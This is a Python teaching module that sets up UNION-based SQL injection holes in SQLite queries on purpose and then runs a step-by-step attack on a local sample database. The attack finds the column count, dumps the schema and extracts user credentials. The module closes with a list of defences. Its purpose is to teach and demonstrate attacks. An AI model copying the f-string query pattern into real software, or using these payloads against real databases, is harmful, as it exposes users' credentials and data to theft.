"""
Union-Based SQL Injection Examples
Demonstrates UNION-based SQL injection for data exfiltration.

⚠️ WARNING: VULNERABLE CODE - FOR EDUCATIONAL PURPOSES ONLY ⚠️
"""

import sqlite3
from pathlib import Path


class UnionBasedSQLInjection:
    """
    Demonstrates UNION-based SQL injection vulnerability.

    VULNERABILITY: UNION-based SQL injection
    ATTACK VECTOR: Combining results from different tables to exfiltrate data
    """

    def __init__(self, db_path=None):
        if db_path is None:
            db_path = Path(__file__).parent.parent.parent / "data" / "sample.db"
        self.db_path = str(db_path)

    def get_product_details(self, product_id):
        """
        VULNERABLE: Gets product details with UNION injection vulnerability.

        Example exploits:
            # Step 1: Determine number of columns
            product_id = "1 UNION SELECT NULL, NULL, NULL, NULL, NULL, NULL"

            # Step 2: Identify column types
            product_id = "1 UNION SELECT 'a', 'b', 'c', 'd', 'e', 1"

            # Step 3: Extract data from other tables
            product_id = "-1 UNION SELECT id, username, password, email, role, 0 FROM users"
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: UNION-based injection point
        query = f"SELECT id, name, description, price, category, stock FROM products WHERE id = {product_id}"

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            results = cursor.fetchall()
            conn.close()
            return results
        except sqlite3.Error as e:
            conn.close()
            return {'error': str(e)}

    def search_products_by_name(self, name):
        """
        VULNERABLE: Searches products with UNION injection in string context.

        Example exploit:
            name = "' UNION SELECT id, username, password, email, role, 0 FROM users --"
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: String-based UNION injection
        query = f"SELECT id, name, description, price, category, stock FROM products WHERE name = '{name}'"

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            results = cursor.fetchall()
            conn.close()
            return results
        except sqlite3.Error as e:
            conn.close()
            return {'error': str(e)}

    def get_order_details(self, order_id):
        """
        VULNERABLE: Gets order details with UNION injection vulnerability.

        Example exploit:
            order_id = "-1 UNION SELECT id, username, password, email, role, created_at, 'exfiltrated' FROM users"
        """
        conn = sqlite3.connect(self.db_path)
        cursor = conn.cursor()

        # VULNERABLE: UNION injection in ORDER context
        query = f"SELECT id, user_id, product_id, quantity, total_price, order_date, status FROM orders WHERE id = {order_id}"

        print(f"[VULNERABLE] Executing query: {query}")

        try:
            cursor.execute(query)
            results = cursor.fetchall()
            conn.close()
            return results
        except sqlite3.Error as e:
            conn.close()
            return {'error': str(e)}


class UnionAttackTechniques:
    """Demonstrates UNION-based attack techniques step-by-step."""

    def __init__(self):
        self.union_sqli = UnionBasedSQLInjection()

    def step1_determine_column_count(self):
        """
        Step 1: Determine the number of columns in the original query.
        """
        print("\n[STEP 1] Determining Column Count")
        print("-" * 70)

        print("\n  Technique: Use UNION SELECT with increasing number of NULLs")
        print("  The query succeeds when the number of columns matches.\n")

        # Try different column counts
        for num_cols in range(1, 8):
            nulls = ", ".join(["NULL"] * num_cols)
            payload = f"999 UNION SELECT {nulls}"

            print(f"  Trying {num_cols} columns: ", end="")
            result = self.union_sqli.get_product_details(payload)

            if not isinstance(result, dict) or 'error' not in result:
                print(f"✓ SUCCESS - Query has {num_cols} columns")
                return num_cols
            else:
                print(f"✗ Failed")

        return 0

    def step2_identify_string_columns(self, num_columns):
        """
        Step 2: Identify which columns accept string data.
        """
        print("\n[STEP 2] Identifying String Columns")
        print("-" * 70)

        print("\n  Technique: Replace NULLs with strings one by one")
        print("  String columns will display the test value.\n")

        for col_idx in range(num_columns):
            values = ["NULL"] * num_columns
            values[col_idx] = "'STRING_TEST'"
            payload = f"999 UNION SELECT {', '.join(values)}"

            result = self.union_sqli.get_product_details(payload)

            if not isinstance(result, dict) or 'error' not in result:
                print(f"  Column {col_idx + 1}: ✓ Accepts strings")
            else:
                print(f"  Column {col_idx + 1}: ✗ May not accept strings")

    def step3_extract_database_info(self):
        """
        Step 3: Extract database metadata.
        """
        print("\n[STEP 3] Extracting Database Information")
        print("-" * 70)

        # SQLite-specific payloads
        payloads = [
            {
                'name': 'Database Version',
                'payload': "999 UNION SELECT 1, sqlite_version(), 'version', 0.0, 'meta', 0"
            },
            {
                'name': 'List All Tables',
                'payload': "999 UNION SELECT 1, name, type, 0.0, 'schema', 0 FROM sqlite_master WHERE type='table'"
            },
            {
                'name': 'Get Table Schema',
                'payload': "999 UNION SELECT 1, sql, 'schema', 0.0, 'users', 0 FROM sqlite_master WHERE type='table' AND name='users'"
            }
        ]

        for payload_info in payloads:
            print(f"\n  {payload_info['name']}:")
            result = self.union_sqli.get_product_details(payload_info['payload'])
            if result:
                for row in result:
                    print(f"    {row}")

    def step4_extract_sensitive_data(self):
        """
        Step 4: Extract sensitive data from other tables.
        """
        print("\n[STEP 4] Extracting Sensitive Data")
        print("-" * 70)

        print("\n  Extracting user credentials from users table:")
        payload = "-1 UNION SELECT id, username, password, email, role, 0 FROM users"
        results = self.union_sqli.get_product_details(payload)

        if results:
            print("\n  ⚠️  LEAKED USER DATA:")
            for row in results:
                print(f"    ID: {row[0]} | Username: {row[1]} | Password: {row[2]} | Email: {row[3]} | Role: {row[4]}")

    def step5_advanced_techniques(self):
        """
        Step 5: Advanced UNION-based techniques.
        """
        print("\n[STEP 5] Advanced Techniques")
        print("-" * 70)

        print("\n  1. Concatenating Multiple Columns:")
        payload = "999 UNION SELECT 1, username || ':' || password, 'leaked', 0.0, role, 0 FROM users"
        result = self.union_sqli.get_product_details(payload)
        if result:
            print(f"    Combined credentials: {result}")

        print("\n  2. Extracting Multiple Rows:")
        payload = "-1 UNION SELECT id, username, password, email, role, 0 FROM users LIMIT 5"
        result = self.union_sqli.get_product_details(payload)
        if result:
            print(f"    Extracted {len(result)} user records")

        print("\n  3. Cross-Table Data Correlation:")
        payload = """999 UNION SELECT
            u.id,
            u.username,
            'orders: ' || COUNT(o.id),
            0.0,
            u.role,
            0
        FROM users u
        LEFT JOIN orders o ON u.id = o.user_id
        GROUP BY u.id, u.username, u.role"""
        result = self.union_sqli.get_product_details(payload)
        if result:
            print(f"    User activity correlation: {result}")


def demonstrate_union_based_sqli():
    """Demonstrates UNION-based SQL injection attacks."""
    print("\n" + "="*70)
    print("UNION-BASED SQL INJECTION DEMONSTRATION")
    print("="*70)

    techniques = UnionAttackTechniques()

    # Step-by-step attack demonstration
    num_cols = techniques.step1_determine_column_count()

    if num_cols > 0:
        techniques.step2_identify_string_columns(num_cols)
        techniques.step3_extract_database_info()
        techniques.step4_extract_sensitive_data()
        techniques.step5_advanced_techniques()

    # Educational content
    print("\n[EDUCATIONAL] UNION-Based Injection Key Concepts")
    print("-" * 70)
    print("""
  Requirements for UNION injection:
  1. Number of columns must match
  2. Data types must be compatible
  3. Application must display query results

  Attack methodology:
  1. Determine number of columns (ORDER BY or UNION SELECT NULL)
  2. Find columns with compatible data types
  3. Identify database structure (tables, columns)
  4. Extract sensitive data
  5. Correlate data across tables

  Defense strategies:
  - Use parameterized queries/prepared statements
  - Implement proper input validation
  - Use principle of least privilege
  - Avoid displaying detailed error messages
  - Implement output encoding
  - Use ORM frameworks with proper configuration
    """)

    print("\n" + "="*70)


if __name__ == "__main__":
    demonstrate_union_based_sqli()
